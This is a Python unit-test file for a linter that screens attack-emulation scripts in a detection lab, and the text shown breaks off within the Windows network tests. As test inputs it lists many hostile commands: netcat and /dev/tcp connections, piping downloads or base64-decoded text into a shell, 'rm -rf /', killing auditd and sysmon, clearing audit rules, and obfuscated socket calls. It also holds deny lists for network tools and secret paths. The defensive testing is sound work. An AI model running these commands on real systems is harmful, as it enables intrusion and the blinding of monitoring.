"""Unit tests for tools/emulation_lint.py: each deny rule, the allowed stand-in patterns,
and the emulation files on main.

    python -m unittest tests.unit.test_emulation_lint -v
"""

from __future__ import annotations

import contextlib
import io
import json
import sys
import tempfile
import unittest
from pathlib import Path

import yaml

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import emulation_lint  # noqa: E402


def lint(command: str) -> tuple[list[dict], list[dict]]:
    lt = emulation_lint.Linter("t", command)
    lt.lint()
    return lt.errors, lt.warnings


def doc(tp: list[dict] | None = None, benign: list[dict] | None = None, **top) -> dict:
    d = {
        "rule": "linux_test_rule",
        "description": "test",
        "true_positive": tp if tp is not None else [
            {"name": "tp", "description": "d", "expect_matches": 1, "command": "true\n"}],
        "benign": benign if benign is not None else [{"name": "b", "description": "d", "command": "true\n"}],
    }
    d.update(top)
    return d


class DenyRules(unittest.TestCase):
    def assertDenied(self, command: str, kind: str | None = None) -> None:
        errors, _ = lint(command)
        self.assertTrue(errors, f"expected a failure for: {command}")
        if kind:
            self.assertIn(kind, {e["kind"] for e in errors}, f"{command}: {errors}")

    def assertAllowed(self, command: str) -> None:
        errors, _ = lint(command)
        self.assertEqual(errors, [], f"expected a pass for: {command}")

    def test_network_tools(self):
        for c in ["nc 192.0.2.10 80", "ncat -l 4444", "netcat 192.0.2.10 1", "socat - TCP:192.0.2.10:80",
                  "telnet 192.0.2.10", "scp /tmp/x lab@192.0.2.10:/tmp/", "sftp lab@192.0.2.10",
                  "rsync -a /tmp/x /tmp/y", "ftp 192.0.2.10", "tftp 192.0.2.10", "nmap 192.0.2.10",
                  "masscan 192.0.2.0/24", "ping -c1 192.0.2.10", "dig a.invalid", "nslookup a.invalid",
                  "host a.invalid", "/usr/bin/nc 192.0.2.10 80"]:
            self.assertDenied(c, "deny-command")

    def test_packages_and_tools(self):
        for c in ["apt install x", "apt-get update", "pip install x", "pip3 install x", "npm i x", "gem install x",
                  "git clone x", "docker ps", "podman ps", "dpkg -i x.deb", "python3 -m pip install x"]:
            self.assertDenied(c, "deny-command")
        self.assertAllowed("dpkg -l coreutils >/dev/null")

    def test_network_config(self):
        for c in ["ip addr", "ip route add default via 192.0.2.1", "ip link", "iptables -F", "nft flush ruleset",
                  "ifconfig eth0 down", "route -n", "arp -a", "tc qdisc show"]:
            self.assertDenied(c, "deny-command")

    def test_kernel_mount_power(self):
        for c in ["modprobe msr", "/sbin/modprobe msr", "insmod x.ko", "rmmod x", "mount /dev/sda1 /mnt",
                  "umount /mnt", "mkfs.ext4 /dev/sdb", "mkfs -t ext4 /dev/sdb", "dd if=/dev/zero of=/dev/sda",
                  "shutdown -h now", "reboot", "poweroff", "halt", "init 0", "systemctl reboot"]:
            self.assertDenied(c, "deny-command")

    def test_modprobe_dry_run_allowed(self):
        self.assertAllowed("modprobe -n -v msr || true")

    def test_protected_services(self):
        for c in ["systemctl stop auditd", "systemctl disable ssh", "systemctl mask rsyslog.service",
                  "systemctl stop sysmon", "service sshd stop", "systemctl kill sshd"]:
            self.assertDenied(c, "deny-command")
        self.assertAllowed("systemctl stop cron || true\nsystemctl try-restart rsyslog.service || true")

    def test_protected_processes(self):
        for c in ["pkill sysmon", "pkill -9 auditd", "pkill -f ssh", "pkill rsys", "killall -q rsyslogd",
                  "killall sshd", "kill $(pidof sshd)", "kill -9 $(pgrep auditd)", "pkill -x 'sshd|nginx'"]:
            self.assertDenied(c, "deny-command")

    def test_reload_signals_allowed(self):
        self.assertAllowed("pkill -HUP -x rsyslogd || true")
        self.assertAllowed("killall -q -USR1 rsyslogd || true")
        self.assertAllowed("pkill -x node || true\npkill -9 -x 'kdevtmpfsi|dbused' || true")

    def test_misc_denies(self):
        self.assertDenied("crontab -r", "deny-command")
        self.assertDenied("history -c", "deny-command")
        self.assertAllowed("runuser -u victim -- bash -c 'history -c'")
        self.assertDenied("chattr +i /tmp/x", "deny-command")
        self.assertDenied("setenforce 0", "deny-command")
        self.assertDenied("usermod -aG sudo labrunner", "deny-command")
        self.assertDenied("passwd labrunner", "deny-command")

    def test_curl_wget_rules(self):
        self.assertAllowed("mkdir -p /tmp/b\ncurl -s --max-time 3 -u lab:lab -o /tmp/b/o http://192.0.2.10:3333/s || true\n"
                           "rm -rf /tmp/b")
        self.assertAllowed("wget -q --tries=1 --timeout=2 -O /tmp/p http://pool.invalid:4444/ || true\nrm -f /tmp/p")
        self.assertDenied("curl -s http://192.0.2.10/", "network")                  # no timeout
        self.assertDenied("curl --max-time 3 http://example.com/", "network")        # real name
        self.assertDenied("curl --max-time 3 http://127.0.0.1:8080/", "network")     # loopback is not a test net
        self.assertDenied("curl --max-time 3 http://192.0.2.10/x | sh", "decode-exec")
        self.assertDenied("wget http://192.0.2.10/", "network")
        self.assertDenied("curl --max-time 3 -o /etc/x http://192.0.2.10/", "write")
        self.assertDenied("curl --max-time 3 -x http://192.0.2.1:8080 http://192.0.2.10/", "network")

    def test_ssh_rules(self):
        self.assertAllowed("ssh -o BatchMode=yes -o ConnectTimeout=2 -o StrictHostKeyChecking=no "
                           "-o ProxyJump=jump.invalid:4444 lab@192.0.2.10 true || true")
        self.assertDenied("ssh lab@192.0.2.10 true", "network")
        self.assertDenied("ssh -o BatchMode=yes -o ConnectTimeout=2 lab@example.com true", "network")
        self.assertDenied("ssh -o BatchMode=yes -o ConnectTimeout=2 -i /tmp/k lab@192.0.2.10 true", "network")
        self.assertDenied("ssh -o BatchMode=yes -o ConnectTimeout=2 -o ProxyCommand='nc %h %p' lab@192.0.2.10 t",
                          "network")

    def test_dev_tcp_and_lab_refs(self):
        self.assertDenied("exec 3<>/dev/tcp/192.0.2.10/80", "network")
        self.assertDenied("echo x > /dev/udp/192.0.2.10/53", "network")
        self.assertDenied("echo 10.66.0.179", "secret-ref")
        self.assertDenied("cat /opt/visi-detect/secrets/driver/range_key", "secret-ref")
        self.assertDenied("ls /home/labrunner/.ssh", "secret-ref")

    def test_ip_literals(self):
        self.assertDenied("echo 8.8.8.8", "ip")
        self.assertDenied("x=10.0.0.5", "ip")
        for ok in ("192.0.2.10", "198.51.100.7", "203.0.113.9", "127.0.0.1", "0.0.0.0"):
            self.assertAllowed(f"echo {ok}")

    def test_hostnames(self):
        self.assertDenied("echo stratum+tcp://pool.minexmr.com:4444", "host")
        self.assertDenied("echo admin@corp.example.com", None)  # .example.com is a real-looking name
        self.assertDenied("echo user@evil.org", "host")
        for ok in ("stratum+tcp://pool.invalid:3333", "ssh://lab@192.0.2.10", "http://localhost:8080/",
                   "lab@jump.test", "https://a.example/x"):
            self.assertAllowed(f"echo '{ok}'")

    def test_decode_exec(self):
        self.assertDenied("echo aGk= | base64 -d | bash", "decode-exec")
        self.assertDenied("echo aGk= | base64 --decode | sh", "decode-exec")
        self.assertDenied("echo 6869 | xxd -r -p | sh", "decode-exec")
        self.assertDenied('eval "$(echo aGk= | base64 -d)"', "decode-exec")
        self.assertDenied('eval "$X"', "decode-exec")
        self.assertAllowed("echo aGk= | base64 -d > /tmp/x\nrm -f /tmp/x")

    def test_writes(self):
        for c in ["echo hi > /etc/passwd", "echo x | tee /etc/hosts", "cp /bin/true /usr/local/bin/x",
                  "mv /etc/hosts /tmp/h", "touch /etc/x", "mkdir -p /opt/x", "sed -i s/a/b/ /etc/hosts",
                  "echo x >> /root/.bashrc", "echo x > relative.txt", "for f in /etc/a /tmp/b; do echo > $f; done",
                  "cat > /etc/x <<'EOF'\nhi\nEOF", "ln -s /bin/true /usr/bin/x", "echo x > $(mktemp -u)"]:
            self.assertDenied(c, "write")
        for c in ["echo hi > /tmp/a; rm -f /tmp/a", "printf x > /var/tmp/q", "mkdir -p /dev/shm/.k",
                  "runuser -u victim -- bash -c 'printf x > /home/victim/.sysinfo'", "echo > /dev/null 2>&1",
                  "echo x > /etc/cron.d/visi-test; rm -f /etc/cron.d/visi-test",
                  "echo x > /etc/systemd/system/visi-x.service", "echo x > /root/.visi-mark",
                  "cd /tmp && echo x > rel.txt && rm rel.txt",
                  'D=/dev/shm/.k\nfindmnt -no OPTIONS /dev/shm | grep -q noexec && D=/var/tmp/.k\nmkdir -p "$D"',
                  'for n in a b; do cp /bin/sleep "/tmp/.emu/$n"; done']:
            self.assertAllowed(c)

    def test_cleanup_exemptions(self):
        unit = ("cat > /etc/systemd/system/c3pool_miner.service <<'EOF'\n[Service]\nExecStart=/bin/sleep 600\nEOF\n"
                "systemctl daemon-reload\nrm -f /etc/systemd/system/c3pool_miner.service\n")
        self.assertAllowed(unit)
        self.assertDenied(unit.replace("rm -f /etc/systemd/system/c3pool_miner.service\n", ""), "write")
        self.assertAllowed("printf x > /root/.sysupd\npython3 -B /root/.sysupd\nrm -f /root/.sysupd")
        self.assertDenied("printf x > /root/.sysupd", "write")
        self.assertDenied("printf x > /root/.bashrc; rm -f /root/.bashrc", "write")

    def test_rm(self):
        for c in ["rm -rf /", "rm -rf /etc", "rm -rf /usr/*", "rm -r /home/", "rm -fr /root", "rm -rf /opt",
                  "rm -rf /boot", "rm -rf /var", 'rm -rf "$UNSET"', "rm --no-preserve-root -rf /"]:
            self.assertDenied(c, "rm")
        self.assertAllowed('D=/tmp/.x\nmkdir -p "$D"\nrm -rf "$D"')
        self.assertAllowed("cd / && rm -rf /tmp/.x")

    def test_computed_command_and_parse(self):
        self.assertDenied("$(echo curl) x", "deny-command")
        self.assertDenied("echo 'unbalanced", "parse")
        self.assertAllowed('"$(readlink -f /usr/bin/python3)" -B /tmp/x.py || true')

    def test_nested_shells_and_wrappers(self):
        self.assertDenied("sh -c 'curl x'", "network")
        self.assertDenied('bash -c "apt-get install -y foo"', "deny-command")
        self.assertDenied("sudo -n docker ps", "deny-command")
        self.assertDenied("runuser -u victim -- git clone x", "deny-command")
        self.assertDenied("nohup nice -n 5 timeout 3 nc -l 1", "deny-command")
        self.assertDenied("su -c 'iptables -F' root", "deny-command")
        self.assertDenied("find /tmp -name x -exec nmap {} \\;", "deny-command")
        self.assertDenied("echo x | xargs wget", "network")
        self.assertDenied("python3 -c 'import os; os.system(\"curl http://192.0.2.10\")'", "deny-command")
        self.assertDenied("perl -e 'system(\"wget x\")'", "deny-command")
        self.assertAllowed("python3 -c 'import time; time.sleep(1)' -o stratum+tcp://pool.example.invalid:3333 &")

    def test_shell_stdin(self):
        self.assertDenied("bash <<'EOF'\ncurl x\nEOF", "network")
        self.assertDenied("bash -s <<< 'nc 192.0.2.10 1'", "deny-command")
        self.assertDenied("echo 'nc 192.0.2.10 1' | sh", "deny-command")
        self.assertDenied("printf 'ls\\nnc a\\n' | bash", "deny-command")
        self.assertDenied("cat /tmp/x | bash", "decode-exec")
        self.assertDenied('echo "$X" | sh', "decode-exec")
        self.assertAllowed("echo 'true' | sh")
        # a script written by a heredoc and run later is checked too
        self.assertDenied("cat > /tmp/x.sh <<'EOF'\nnc 192.0.2.10 80\nEOF\nbash /tmp/x.sh\nrm -f /tmp/x.sh",
                          "deny-command")
        self.assertAllowed("cat > /tmp/c.json <<'EOF'\n{\"url\": \"stratum+tcp://pool.invalid:3333\"}\nEOF\n"
                           "rm -f /tmp/c.json")

    def test_standins_allowed(self):
        self.assertAllowed("mkdir -p /tmp/.x && cp /bin/true /tmp/.x/modprobe\nsh -c '/tmp/.x/modprobe msr "
                           "allow_writes=on' || true\nrm -rf /tmp/.x")
        self.assertAllowed("mkdir -p /tmp/b && cp /bin/true /tmp/b/docker\n/tmp/b/docker -H ssh://lab@192.0.2.10 ps "
                           "|| true\nrm -rf /tmp/b")
        self.assertAllowed("mkdir -p /tmp/.x && cp /bin/true /tmp/.x/nc\ncd /tmp/.x && ./nc -l 4444 || true\n"
                           "cd / && rm -rf /tmp/.x")
        self.assertAllowed("( exec -a ssh /tmp/.x/procq -h ssh -lan 192.0.2.10 ) || true")
        self.assertAllowed("mkdir -p /tmp/visi-node && cp /bin/bash /tmp/visi-node/node\n"
                           "runuser -u victim -- /tmp/visi-node/node -c 'python3 /home/victim/.sysinfo; true'\n"
                           "rm -rf /tmp/visi-node")
        # a stand-in shell body is still checked
        self.assertDenied("cp /bin/bash /tmp/sh2 && /tmp/sh2 -c 'curl x'", "network")

    def test_cleanup_warning(self):
        errors, warnings = lint("mkdir -p /tmp/.y && cp /bin/true /tmp/.y/z")
        self.assertEqual(errors, [])
        self.assertEqual([w["kind"] for w in warnings], ["cleanup"])
        _, warnings = lint("mkdir -p /tmp/.y\nrm -rf /tmp/.y")
        self.assertEqual(warnings, [])


class Bypasses(unittest.TestCase):
    """Commands that once passed the lint while reaching the network, the range or the recorder."""

    def assertDenied(self, command: str, kind: str | None = None) -> None:
        DenyRules.assertDenied(self, command, kind)

    def assertAllowed(self, command: str) -> None:
        DenyRules.assertAllowed(self, command)

    def test_interpreters_are_allowlisted(self):
        self.assertDenied("python3 - <<'X'\nimport socket\nsocket.create_connection(('10.6'+'6.0.175',22),3)\nX",
                          "deny-command")
        self.assertDenied("python3 -c 'import socket,struct;socket.create_connection((socket.inet_ntoa("
                          "struct.pack(\"!I\",174194863)),22),3)'", "deny-command")
        self.assertDenied("python3 -c \"open('/var/log/sysmon.log','a').write('x')\"", "deny-command")
        self.assertDenied("python3 -c 'print(f\"{1}\")'", "deny-command")
        self.assertDenied("python3\nimport socket", "decode-exec")          # reads the rest of the test as code
        self.assertDenied("echo 'import os' | python3", "decode-exec")
        self.assertDenied("python3 -m smtpd", "deny-command")
        self.assertDenied("perl -e 'use IO::Socket::INET; IO::Socket::INET->new(PeerAddr=>\"10.6\".\"6.0.175:22\")'",
                          "deny-command")
        self.assertDenied("ruby -e 'puts 1'", "deny-command")
        self.assertDenied("awk 'BEGIN{s=\"/inet/tcp/0/10.6\" \"6.0.175/22\"; print \"x\" |& s}'", "deny-command")
        self.assertDenied("awk 'BEGIN{system(\"id\")}'", "deny-command")
        self.assertDenied("timeout 3 openssl s_client -connect 10.6''6.0.175:443", "deny-command")
        self.assertDenied("lua -e 'print(1)'", "deny-command")
        self.assertAllowed("python3 -c 'import sys; print(sys.argv[1])' x\npython3 -m json.tool /tmp/x.json || true")
        self.assertAllowed("awk '{print $1}' /etc/passwd >/dev/null\nopenssl version\nperl -v >/dev/null")

    def test_scripts_the_test_writes_are_checked(self):
        self.assertDenied("printf 'import socket\\nsocket.socket().connect((\"192.0.2.1\",1))\\n' > /tmp/x.py\n"
                          "python3 /tmp/x.py\nrm -f /tmp/x.py", "deny-command")
        self.assertDenied("printf 'curl x\\n' > /tmp/x.sh\nbash /tmp/x.sh\nrm -f /tmp/x.sh", "network")
        self.assertDenied("printf '#!/bin/sh\\nnc 192.0.2.10 1\\n' > /tmp/x\nchmod +x /tmp/x\n/tmp/x\nrm -f /tmp/x",
                          "deny-command")
        self.assertDenied("echo aGk= | base64 -d > /tmp/x\nchmod +x /tmp/x\n/tmp/x\nrm -f /tmp/x", "exec")
        # a copy of a real program is that program
        self.assertDenied("mkdir -p /tmp/.x && cp /usr/bin/curl /tmp/.x/upd\n/tmp/.x/upd http://192.0.2.10/\n"
                          "rm -rf /tmp/.x", "network")
        self.assertAllowed("printf 'import time\\ntime.sleep(1)\\n' > /tmp/x.py\npython3 /tmp/x.py\nrm -f /tmp/x.py")

    def test_network_after_quote_removal(self):
        self.assertDenied('exec 3<"/dev/t"cp/10.6"6.0.175"/22', "network")
        self.assertDenied("echo x > /dev/t''cp/192.0.2.10/80", "network")
        self.assertDenied("echo 10.6''6.0.1", "secret-ref")
        self.assertDenied("echo lab''runner", "secret-ref")
        for c in ("echo 174194863", "echo 0x0a4200af", "echo 012.0102.0.0257", "echo 10.4325807"):
            self.assertDenied(c, "ip")
        self.assertAllowed("sleep 0.5\necho 1.10 3.2.1")

    def test_curl_option_forms(self):
        self.assertDenied("curl -m 3 --connect-to=::10.6''6.0.175:22 http://192.0.2.10/", "network")
        self.assertDenied("curl -m 3 --proxy=192.0.2.1:3128 http://192.0.2.10/", "network")
        self.assertDenied("curl -m 3 --socks5-hostname 192.0.2.1:1080 http://192.0.2.10/", "network")
        self.assertDenied("curl -m3 -Kx.cfg http://192.0.2.10/", "network")
        self.assertDenied("wget -T 3 -e use_proxy=yes http://192.0.2.10/", "network")
        self.assertDenied("curl -so /etc/x -m 3 http://192.0.2.10/", "write")
        self.assertAllowed("curl -sSm 5 http://192.0.2.10/ || true")
        self.assertAllowed("mkdir -p /tmp/b\ncurl -so /tmp/b/x -m 3 http://192.0.2.10/\nwget -qO /tmp/b/y -T 3 "
                           "http://192.0.2.10/\nrm -rf /tmp/b")

    def test_ssh_glued_options(self):
        base = "ssh -o BatchMode=yes -o ConnectTimeout=3 "
        self.assertDenied(base + "-oProxyCommand='touch /etc/x' a@host.invalid true", "network")
        self.assertDenied(base + "-i/root/key a@host.invalid true", "network")
        self.assertDenied(base + "-Jjump.evil.org a@host.invalid true", "network")
        self.assertDenied(base + "-vvoProxyCommand=x a@host.invalid true", "network")
        self.assertDenied(base + "a@host.invalid -o Hostname=10.66.0.1 true", "network")
        self.assertAllowed("ssh -oBatchMode=yes -oConnectTimeout=3 a@host.invalid true || true")

    def test_printf_and_echo_into_a_shell(self):
        self.assertDenied("printf '%s' 'rm -rf /etc' | bash", "rm")
        self.assertDenied("printf '%s %s\\n' nc 192.0.2.10 | sh", "deny-command")
        self.assertDenied("echo -e '\\x6ec 192.0.2.10 1' | bash", "deny-command")

    def test_words_bash_rewrites(self):
        self.assertDenied("$'\\x72m' -rf /etc", "rm")
        self.assertDenied("{rm,-rf,/etc}", "rm")
        self.assertDenied("/usr/bin/r? -rf /etc", "deny-command")
        self.assertDenied("/usr/sbin/modprob? dummy", "deny-command")
        self.assertDenied("rm -rf /e?c", "rm")
        self.assertAllowed("mkdir -p /tmp/.e/{a,b}\nrm -rf /tmp/.e/*\nrm -rf /tmp/.e\n[ -d /tmp ] && echo '*?'")

    def test_recorder_plumbing(self):
        for c in ["auditctl -D", "auditctl -e 0", "auditctl -m forged", "/opt/sysmon/sysmon -u",
                  "logger -t sysmon '<Event/>'", "echo x | systemd-cat -t sysmon", "kill -9 $(pgrep sysm[o]n)",
                  "kill -9 $(pidof 'sysm*')", "kill -9 -1", "systemctl start reboot.target",
                  "systemctl stop systemd-journald", "systemctl freeze sysmon", "nsenter -t 1 -n ip link",
                  "unshare -n true", "chroot / true", "systemd-run curl x", "logrotate -f /etc/logrotate.conf"]:
            self.assertDenied(c, "deny-command")
        for c in ["rm -rf /opt/sysmon", "rm -f /etc/audit/rules.d/*", "chmod 000 /opt/sysmon/sysmon",
                  "chmod 000 /var/log/sysmon.log", "chown nobody /var/log/audit/audit.log",
                  "rm -f /usr/local/sbin/visi-rec /etc/rsyslog.d/30-sysmon.conf", "shred -u /var/log/sysmon.log",
                  "find / -name x -exec rm -rf {} +", "tar -xf /tmp/x.tar -C /etc", "unzip -o /tmp/x.zip -d /etc",
                  "cp /tmp/x --target-directory=/usr/local/sbin", "cp -t/usr/local/sbin /tmp/x",
                  "rm -rf /usr/lib"]:
            self.assertDenied(c)
        self.assertAllowed("mkdir -p /tmp/.u && tar -xf /tmp/a.tar -C /tmp/.u\nrm -rf /tmp/.u /tmp/a.tar\n"
                           "chmod 644 /tmp/x 2>/dev/null || true\nrm -f /etc/motd.d/none 2>/dev/null || true")


class Schema(unittest.TestCase):
    def test_valid(self):
        self.assertTrue(emulation_lint.lint_doc(doc())["passed"])

    def test_problems(self):
        bad = [
            doc(true_positive=None),
            doc(tp=[]),
            doc(benign=[]),
            doc(rule="Bad Name"),
            doc(description=""),
            doc(tp=[{"name": "x", "description": "d", "command": "true"}]),  # no expect_matches
            doc(tp=[{"name": "x", "description": "d", "expect_matches": "1", "command": "true"}]),
            doc(tp=[{"name": "x", "description": "d", "expect_matches": True, "command": "true"}]),
            doc(benign=[{"name": "x", "command": "true"}]),
            doc(benign=[{"name": "x", "description": "d", "command": "true", "extra": 1}]),
            doc(tp=[{"name": f"t{i}", "description": "d", "expect_matches": 1, "command": "true"} for i in range(11)]),
            doc(benign=[{"name": f"b{i}", "description": "d", "command": "true"} for i in range(11)]),
            doc(benign=[{"name": "b", "description": "d", "command": "true\n" * 1001}]),
            doc(other=1),
            [],
        ]
        for d in bad:
            res = emulation_lint.lint_doc(d)
            self.assertFalse(res["passed"], d if not isinstance(d, dict) else list(d))
        self.assertEqual(emulation_lint.lint_doc(doc(benign=[{"name": "b", "description": "d",
                                                               "command": "true\n" * 1001}]))["errors"][0]["kind"],
                         "size")

    def test_ten_is_allowed(self):
        d = doc(tp=[{"name": f"t{i}", "description": "d", "expect_matches": 0, "command": "true"} for i in range(10)],
                benign=[{"name": f"b{i}", "description": "d", "command": "true"} for i in range(10)])
        self.assertTrue(emulation_lint.lint_doc(d)["passed"])

    def test_invalid_yaml(self):
        res = emulation_lint.lint_text("rule: [unclosed")
        self.assertFalse(res["passed"])


class Cli(unittest.TestCase):
    def run_cli(self, *argv) -> tuple[int, str]:
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf):
            code = emulation_lint.main(list(argv))
        return code, buf.getvalue()

    def test_json_and_exit_codes(self):
        with tempfile.TemporaryDirectory() as tmp:
            good = Path(tmp) / "linux_test_rule.yaml"
            good.write_text(yaml.safe_dump(doc()), encoding="utf-8")
            code, out = self.run_cli(str(good), "--json")
            self.assertEqual(code, 0)
            self.assertEqual(json.loads(out), {"passed": True, "errors": [], "warnings": []})
            bad = Path(tmp) / "linux_test_rule2.yaml"
            bad.write_text(yaml.safe_dump(doc(rule="linux_test_rule2", benign=[
                {"name": "b", "description": "d", "command": "curl http://192.0.2.10/"}])), encoding="utf-8")
            code, out = self.run_cli(str(bad), "--json")
            self.assertEqual(code, 1)
            res = json.loads(out)
            self.assertFalse(res["passed"])
            self.assertEqual({e["kind"] for e in res["errors"]}, {"network"})
            self.assertTrue(all({"test", "kind", "message"} <= set(e) for e in res["errors"]))

    def test_rule_must_match_file_name(self):
        with tempfile.TemporaryDirectory() as tmp:
            f = Path(tmp) / "other_name.yaml"
            f.write_text(yaml.safe_dump(doc()), encoding="utf-8")
            code, _ = self.run_cli(str(f))
            self.assertEqual(code, 1)


class FilesOnMain(unittest.TestCase):
    def test_every_emulation_passes(self):
        files = sorted((ROOT / "emulation").glob("*.yaml"))
        self.assertTrue(files)
        for f in files:
            res = emulation_lint.lint_file(f)
            self.assertEqual(res["errors"], [], f.name)


# ---------------------------------------------------------------- Windows (platform: windows)

def wlint(command: str) -> tuple[list[dict], list[dict]]:
    lt = emulation_lint.WinLinter("t", command)
    lt.lint()
    return lt.errors, lt.warnings


def wdoc(command: str, platform="windows") -> dict:
    return {"rule": "win_test_rule", "platform": platform, "description": "test",
            "true_positive": [{"name": "tp", "description": "d", "expect_matches": 1, "command": command}],
            "benign": [{"name": "b", "description": "d", "command": "whoami\n"}]}


STANDIN = "New-Item -ItemType Directory -Force -Path C:\\visi-tmp\\x | Out-Null\n"
CLEANUP = "\nRemove-Item -Recurse -Force C:\\visi-tmp\\x"


class WindowsBase(unittest.TestCase):
    def assertDenied(self, command: str, kind: str | None = None) -> None:
        errors, _ = wlint(command)
        self.assertTrue(errors, f"expected a failure for: {command!r}")
        if kind:
            self.assertIn(kind, {e["kind"] for e in errors}, f"{command!r}: {errors}")

    def assertAllDenied(self, commands: list[str], kind: str | None = None) -> None:
        for c in commands:
            with self.subTest(command=c):
                self.assertDenied(c, kind)

    def assertAllowed(self, command: str) -> None:
        errors, _ = wlint(command)
        self.assertEqual(errors, [], f"expected a pass for: {command!r}")


class WindowsEmulation(WindowsBase):
    def test_real_emulation_passes_with_no_warnings(self):
        res = emulation_lint.lint_file(ROOT / "emulation" / "win_xmrig_style_miner_execution.yaml")
        self.assertEqual(res["errors"], [])
        self.assertEqual(res["warnings"], [])

    def test_platform_selects_the_policy(self):
        self.assertTrue(emulation_lint.lint_doc(wdoc("whoami /all\n"))["passed"])
        self.assertFalse(emulation_lint.lint_doc(wdoc("iex 'whoami'\n"))["passed"])
        # PowerShell is not bash: under linux the same command is denied
        self.assertFalse(emulation_lint.lint_doc(wdoc("& C:\\Windows\\System32\\whoami.exe *> $null\n",
                                                      platform="linux"))["passed"])
        self.assertTrue(emulation_lint.lint_doc(doc(platform="linux"))["passed"])
        self.assertTrue(emulation_lint.lint_doc(doc())["passed"])

    def test_platform_values(self):
        for bad in ("macos", "Windows", "", None, 1, ["windows"]):
            res = emulation_lint.lint_doc(wdoc("whoami\n", platform=bad))
            self.assertFalse(res["passed"], bad)
            self.assertIn("schema", {e["kind"] for e in res["errors"]})

    def test_allowed_scripts(self):
        for c in [
            "Get-Process | Sort-Object CPU -Descending | Select-Object -First 5 | Out-Null",
            "& C:\\Windows\\System32\\whoami.exe /all *> $null",
            "whoami /all; hostname; tasklist /v /fo csv | Out-Null",
            STANDIN + "Copy-Item C:\\Windows\\System32\\whoami.exe C:\\visi-tmp\\x\\curl.exe\n"
                      "& C:\\visi-tmp\\x\\curl.exe http://192.0.2.10/ *> $null" + CLEANUP,
            STANDIN + "Copy-Item C:\\Windows\\System32\\whoami.exe C:\\visi-tmp\\x\\powershell.exe\n"
                      "& C:\\visi-tmp\\x\\powershell.exe -enc ZQBj *> $null" + CLEANUP,
            STANDIN + "Copy-Item C:\\Windows\\System32\\cmd.exe C:\\visi-tmp\\x\\svc.exe\n"
                      "& C:\\visi-tmp\\x\\svc.exe /c echo hi *> $null" + CLEANUP,
            "$d = Join-Path $env:TEMP 'a'\nNew-Item -ItemType Directory -Force -Path $d | Out-Null\n"
            "Copy-Item C:\\Windows\\System32\\whoami.exe \"$d\\b.exe\"\n& \"$d\\b.exe\" -x\n"
            "Remove-Item -Recurse -Force $d",
            "$d = \"${env:TEMP}\\a\"\nNew-Item -ItemType Directory -Force -Path $d | Out-Null\nRemove-Item -Recurse $d",
            "cmd /c \"echo hello > C:\\visi-tmp\\h.txt\"\nRemove-Item C:\\visi-tmp\\h.txt",
            "Set-Content -Path C:\\visi-tmp\\s.ps1 -Value 'Write-Output hi'\n& C:\\visi-tmp\\s.ps1\n"
            "powershell -NoProfile -File C:\\visi-tmp\\s.ps1\nRemove-Item C:\\visi-tmp\\s.ps1",
            "Set-Content -Path C:\\visi-tmp\\s.cmd -Value 'echo hi'\ncmd /c C:\\visi-tmp\\s.cmd\n"
            "Remove-Item C:\\visi-tmp\\s.cmd",
            "powershell -NoProfile -NonInteractive -Command \"Get-Process | Out-Null\"",
            "powershell -nop -w hidden -c \"whoami\"",
            "New-Item -Path HKCU:\\Software\\visi-test -Force | Out-Null\n"
            "Set-ItemProperty -Path HKCU:\\Software\\visi-test -Name a -Value 1\n"
            "Remove-Item -Path HKCU:\\Software\\visi-test -Recurse",
            "Set-ItemProperty -Path HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run -Name visi-run -Value x\n"
            "Remove-ItemProperty -Path HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run -Name visi-run",
            "New-LocalUser -Name visi-u1 -NoPassword | Out-Null\n"
            "Add-LocalGroupMember -Group Administrators -Member visi-u1\nRemove-LocalUser -Name visi-u1",
            "$p = Start-Process -FilePath C:\\Windows\\System32\\whoami.exe -PassThru -WindowStyle Hidden\n"
            "Stop-Process -Id $p.Id -Force -ErrorAction SilentlyContinue",
            "Get-Service sysmon64 | Out-Null; sc.exe query sysmon64; net user; reg query HKLM\\SOFTWARE\\Microsoft",
            "# a comment\n<# a block\ncomment #>\nWrite-Output @'\nonly text here\n'@ | Out-Null",
            "[System.Diagnostics.Process]::GetCurrentProcess().PriorityClass = 'BelowNormal'",
            "$x = 0\nforeach ($i in 1..2000) { $x += $i }\nif ($x -gt 5) { Write-Output $x } else { Write-Output 0 }",
            "1..3 | ForEach-Object { $_ * 2 } | Out-Null\n$h = @{ a = 1; b = 'two' }; $h.a | Out-Null",
            "[IO.File]::WriteAllText('C:\\visi-tmp\\a.txt', 'x'); Remove-Item C:\\visi-tmp\\a.txt",
            "Push-Location C:\\visi-tmp\nNew-Item -ItemType Directory -Force -Path .\\q | Out-Null\nPop-Location\n"
            "Remove-Item -Recurse -Force C:\\visi-tmp\\q",
            "New-Item -ItemType Directory -Path C:\\ProgramData\\Vendor -Force | Out-Null\n"
            "Remove-Item -Recurse C:\\ProgramData\\Vendor",
            "try { Get-Item C:\\none -ErrorAction Stop } catch { Write-Output $_.Exception.Message }",
            "Start-Process -FilePath cmd.exe -ArgumentList '/c', 'echo hi' -Wait -WindowStyle Hidden",
            "taskkill /f /im procq.exe; Stop-Process -Name procq -ErrorAction SilentlyContinue",
            "certutil -hashfile C:\\Windows\\System32\\whoami.exe SHA256; ipconfig /all",
            "function Say-Hi { param($n) Write-Output \"hi $n\" }\nSay-Hi bob\n& { Write-Output 'block' }",
        ]:
            with self.subTest(command=c):
                self.assertAllowed(c)

    def test_cleanup_warning(self):
        errors, warnings = wlint("New-Item -ItemType Directory -Force -Path C:\\visi-tmp\\left | Out-Null")
        self.assertEqual(errors, [])
        self.assertEqual([w["kind"] for w in warnings], ["cleanup"])
        _, warnings = wlint(STANDIN + "Copy-Item C:\\Windows\\System32\\whoami.exe C:\\visi-tmp\\x\\a.exe" + CLEANUP)
        self.assertEqual(warnings, [])


class WindowsNetwork(WindowsBase):
    def test_download_and_transfer(self):
        self.assertAllDenied([
            "Invoke-WebRequest -Uri http://192.0.2.10/ -OutFile C:\\visi-tmp\\x", "iwr http://192.0.2.10/",
            "curl http://192.0.2.10/", "wget http://192.0.2.10/", "curl.exe http://192.0.2.10/",
            "irm http://192.0.2.10/", "Invoke-RestMethod http://192.0.2.10/",
            "Start-BitsTransfer -Source http://192.0.2.10/x -Destination C:\\visi-tmp\\x",
            "bitsadmin /transfer x http://192.0.2.10/x C:\\visi-tmp\\x",
